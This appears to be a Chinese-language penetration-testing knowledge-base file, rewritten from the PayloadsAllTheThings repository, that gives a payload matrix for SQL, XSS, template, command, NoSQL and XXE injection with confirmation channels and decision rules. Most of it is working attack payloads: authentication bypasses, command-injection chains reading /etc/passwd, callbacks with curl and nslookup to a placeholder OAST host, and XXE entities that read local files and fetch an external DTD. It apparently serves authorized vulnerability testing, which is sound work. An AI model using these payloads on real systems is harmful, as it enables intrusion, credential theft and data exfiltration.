derived_from: swisskyrepo/PayloadsAllTheThings@08ea40e77db3f42ef8f20c65196f3936a19b6c86
上游路径：`kb/upstream/patt/` 下对应类目目录（MIT）；本文件为摘编与重写，不是原文拷贝。

# 类目载荷矩阵

每个类目给：代表载荷（按用途分组）、该用哪条通道确认、最小判定。载荷一律放进代码块，避免表格转义破坏语法。

## SQL Injection

来源类目：`SQL Injection`（`README.md` 及各 DBMS 分文件 `MySQL Injection.md`、`MSSQL Injection.md`、`PostgreSQL Injection.md`、`OracleSQL Injection.md`、`SQLite Injection.md`、`DB2 Injection.md`、`BigQuery Injection.md`、`Cassandra Injection.md`）。

```sql
-- 认证绕过 / 布尔对
' or 1=1-- -
' AND '1'='1
' AND '1'='2
-- 联合
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL,NULL-- -
-- 报错（按库选一条）
' AND extractvalue(1,concat(0x7e,version()))-- -        -- MySQL
' AND 1=CONVERT(int,@@version)-- -                       -- MSSQL
' AND CAST((SELECT version()) AS int)-- -                 -- PostgreSQL
-- 时间
' AND SLEEP(5)-- -                                       -- MySQL
'; WAITFOR DELAY '00:00:05'-- -                           -- MSSQL
' AND 1=(SELECT 1 FROM pg_sleep(5))-- -                   -- PostgreSQL
```

- 通道：布尔（长度/关键词）→ 时间（≥3 次采样）→ OAST（MSSQL `xp_dirtree`、Oracle `UTL_HTTP`、PG `COPY ... TO PROGRAM` 的出网行为）。
- 判定：布尔对差异稳定、或时间中位差 ≥4s、或回连到达，三者之一即可；库指纹只用于定优先载荷。
- 备注：`SLEEP` 型载荷在 MySQL 里若被括号包裹要变形（`SLEEP(1) /*' or SLEEP(1) or '" or SLEEP(1) or "*/`），该 polyglot 见上游 `Polyglot Injection` 小节。

## XSS Injection

来源类目：`XSS Injection`（`README.md`、`1 - XSS Filter Bypass.md`、`2 - XSS Polyglot.md`、`3 - XSS Common WAF Bypass.md`、`4 - CSP Bypass.md`、`5 - XSS in Angular.md`）。

```html
<script>alert(1)</script>
"><img src=x onerror=alert(1)>
'><svg/onload=alert(1)>
<a href="javascript:alert(1)">x</a>
<iframe srcdoc="<script>alert(1)</script>">
{{constructor.constructor('alert(1)')()}}   <!-- Angular/CSTI 面 -->
```

- 通道：反射看响应原文与渲染后 DOM；存储型换第二会话或二次访问路径；DOM 型必须看 sink（`innerHTML`、`location`、`eval`、`setAttribute`）。
- 判定：执行证据要能指出源（可控参数）与汇（sink），并说明触发动作；CSP 存在时先读策略再判断是否可执行。
- 备注：polyglot 一条覆盖多上下文，见上游 `2 - XSS Polyglot.md`；CSP 绕过路径见 `4 - CSP Bypass.md`。

## Server Side Template Injection

来源类目：`Server Side Template Injection`（`README.md` 及引擎分文件 `Python.md`、`PHP.md`、`Java.md`、`Ruby.md`、`JavaScript.md`、`ASP.md`、`Elixir.md`）。

```text
${{<%[%'"}}%\.        -- 通用探针，触发模板语法错误
{{7*7}}               -- Jinja2 / Twig / Nunjucks
{{7*'7'}}             -- 49 与 7777777 可区分引擎族
${7*7}                -- Freemarker / JSP EL
#{7*7}                -- Thymeleaf / Ruby ERB 变体
<%= 7*7 %>            -- ERB / ASP
{7*7}                 -- Smarty 变体
*{7*7}                -- Thymeleaf 选择器
{{(1/0).zxy.zxy}}     -- 报错定语言
```

- 布尔对（避免外部干扰造成假阳）：`{{(3*4/2)}}` 对 `{{3*)2(/4}}`；`{{((7*8)/(2*4))}}` 对 `{{7)(*)8)(2/(*4}}`。真值稳定、错误值报错，才算命中。
- 判定：算术被求值（`49`）＋另一引擎族载荷不复现，才能定引擎；只出现报错文本不算注入证明。
- 备注：报错到语言的对照表（`ZeroDivisionError`→Python、`java.lang.ArithmeticException`→Java、`Division by zero`→PHP 等）见上游 `Universal Detection Payloads`。

## Command Injection

来源类目：`Command Injection`（`README.md` 的 `Chaining Commands`、`Argument Injection`、`Filter Bypasses`、`Data Exfiltration` 小节）。

```bash
;id
|id
||id
&&id
`id`
$(id)
%0aid
;${IFS}id
c'a't${IFS}/etc/passwd
```

- 通道：回显 → 时间（`;sleep 5`）→ OAST（`;curl OAST_DOMAIN`、`;nslookup OAST_DOMAIN`）。
- 判定：回显必须来自命令输出而非应用文案；时间差要 ≥4s 并有对照；参数注入（`-o`、`--output`）单独记一类，因为它不需要元字符。
- 备注：无空格、引号、`$@`、反斜杠换行、花括号展开等写法都在上游 `Filter Bypasses` 下，逐条试过再判 `ruled-out`。

## NoSQL Injection

来源类目：`NoSQL Injection`（`README.md` 的 MongoDB 操作符表与示例）。

```text
username[$ne]=toto&password[$ne]=toto
login[$regex]=^adm&pass[$ne]=x
login[$gt]=admin&login[$lt]=test&pass[$ne]=1
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":{"$gt":""},"password":{"$gt":""}}
{"$where":"sleep(5000)"}
{"$where":"this.password==='x'"}
';return true;var x='
```

- 通道：布尔（登录成功/结果集变化）、时间（`$where` 内 `sleep`）、报错（类型不匹配）。
- 判定：错误用户名 + 同一操作符仍成功才算绕过；正常凭据失败但注入成功，也属有效证据。
- 备注：JSON 端点要同时试「字符串里塞操作符对象」和「整体替换为对象」两种写法；表单端点用 `PARAM[$ne]` 语法。

## XXE Injection

来源类目：`XXE Injection`（`README.md` 的 `Classic XXE`、`PHP Wrapper Inside XXE`、`XInclude Attacks`、`Out of Band XXE`、`Error Based`、`XXE on JSON Endpoints` 小节）。

```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">]><r>&x;</r>
<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % f SYSTEM "http://OAST_DOMAIN/x.dtd">%f;%param;]><r>&out;</r>
```

- 通道：回显（实体内容出现在响应）→ 报错（本地 DTD 触发）→ OAST（外部 DTD 取文件内容）。
- 判定：能读到本地文件、或外部 DTD 被请求、或错误信息含文件片段；只收到 500 不算。
- 备注：JSON 端点可先试「改 `Content-Type: application/xml` 后重放 body」，再看是否进入 XML 解析器；`XInclude` 用于 `DOCTYPE` 不可控的场景。

## 组合与优先级

1. 有 OAST 通道时先跑 OAST，一次回连等于省掉十轮布尔。
2. 报错回显优先于盲测，因为它同时给出库/语言/版本。
3. 同一参数上，SQLi 与 NoSQL 不共享载荷；先判后端类型（报错、行为、前端栈），再选类目。
4. 每类至少 2 个通道或 2 个位置有同向结论，才在台账里写 `proved`。
